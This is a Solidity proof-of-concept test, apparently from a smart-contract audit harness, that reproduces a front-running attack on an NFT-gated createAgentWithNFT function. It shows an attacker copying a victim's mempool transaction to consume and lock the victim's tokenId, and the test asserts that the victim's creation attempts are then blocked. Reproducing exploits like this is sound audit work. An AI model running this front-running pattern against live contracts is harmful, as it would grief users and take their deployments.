// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9005_L10b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _attacker(attacker);
        _victim(victim);

        uint256 tokenId = 42;
        nft.mint(victim, tokenId);

        // Probe: legitimate NFT-gated agent creation succeeds before attack.
        uint256 probeToken = 7;
        nft.mint(victim, probeToken);
        vm.prank(victim);
        bool okBefore = _probe("nft_agent_create", address(blueprint),
            abi.encodeCall(
                blueprint.createAgentWithNFT,
                (projectId, "base64Proposal", address(0), "serverURL", probeToken)
            ));
        assertTrue(okBefore, "legit creation failed before attack");

        // Attacker front-runs victim's pending createAgentWithNFT(tokenId=42)
        // copied from the public mempool, with higher gas.
        vm.prank(attacker);
        bytes32 reqId = blueprint.createAgentWithNFT(
            projectId, "base64Proposal", address(0), "serverURL", tokenId
        );
        assertTrue(reqId != bytes32(0), "attacker front-run failed");
        assertEq(blueprint.getLatestDeploymentRequestID(attacker), reqId, "attacker did not capture deployment");

        // Victim's tx lands later and reverts: tokenId consumed.
        vm.prank(victim);
        vm.expectRevert("NFT token id already used");
        blueprint.createAgentWithNFT(
            projectId, "base64Proposal", address(0), "serverURL", tokenId
        );

        // tokenId is locked: even the victim cannot reuse it; only admin reset helps.
        assertEq(uint256(blueprint.nftTokenIdMap(tokenId)), uint256(BlueprintCore.Status.Pickup), "tokenId not locked");

        // Probe: a fresh legitimate creation by the victim is now blocked
        // (attacker griefed every tokenId the victim tries to use).
        vm.prank(attacker);
        blueprint.createAgentWithNFT(
            projectId, "base64Proposal", address(0), "serverURL", probeToken
        );
        vm.prank(victim);
        bool okAfter = _probe("nft_agent_create", address(blueprint),
            abi.encodeCall(
                blueprint.createAgentWithNFT,
                (projectId, "base64Proposal", address(0), "serverURL", probeToken)
            ));
        assertFalse(okAfter, "victim creation not blocked");
    }
}
